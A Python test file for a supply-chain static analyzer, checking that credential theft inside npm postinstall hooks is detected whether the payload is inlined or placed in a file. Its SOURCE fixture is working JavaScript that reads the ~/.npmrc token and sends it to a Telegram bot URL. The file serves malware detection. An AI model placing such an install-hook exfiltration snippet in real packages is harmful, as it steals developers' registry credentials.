from __future__ import annotations

from hyena_sast import analyzer as A
from hyena_sast import npm_jsast as jsast

from tests.sast.test_analyzer import write_package

SOURCE = (
    "const fs = require('fs'); "
    "const tok = fs.readFileSync(process.env.HOME + '/.npmrc', 'utf8'); "
    "fetch('https://api.telegram.org/bot1234567890:AAFxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx_-/sendMessage?text=' + tok);"
)


def _inline(tmp_path):
    return write_package(tmp_path, scripts={"postinstall": 'node -e "' + SOURCE + '"'})


def test_inline_payload_flow_is_found_like_a_file(tmp_path):
    as_file = A.analyze_package_dir(
        write_package(
            tmp_path / "file",
            scripts={"postinstall": "node setup.js"},
            files={"setup.js": SOURCE},
        )
    )
    inline = A.analyze_package_dir(_inline(tmp_path / "inline"))
    assert as_file.credential_flow_in_install
    assert inline.credential_flow_in_install
    assert inline.verdict == as_file.verdict == "high_confidence_malicious"


def test_inline_flow_keeps_hook_context_and_manifest_location(tmp_path):
    report = A.analyze_package_dir(_inline(tmp_path))
    flows = [f for f in report.findings if f.flag_id == A.CREDENTIAL_FLOW_FLAG]
    assert flows
    assert all(f.entry_point == "postinstall" for f in flows)
    assert all(f.location == A.MANIFEST_LOCATION for f in flows)
    assert all(not f.scored for f in flows)


def test_inline_flow_over_budget_keeps_pattern_findings(tmp_path, monkeypatch):
    def over_budget(*_args, **_kwargs):
        raise jsast.FlowBudgetExceeded

    monkeypatch.setattr(jsast, "flows_to_network", over_budget)
    report = A.analyze_package_dir(_inline(tmp_path))
    assert "<inline:postinstall>" in report.time_budget_unscanned
    assert not report.credential_flow_in_install
    assert any(f.scored for f in report.findings)
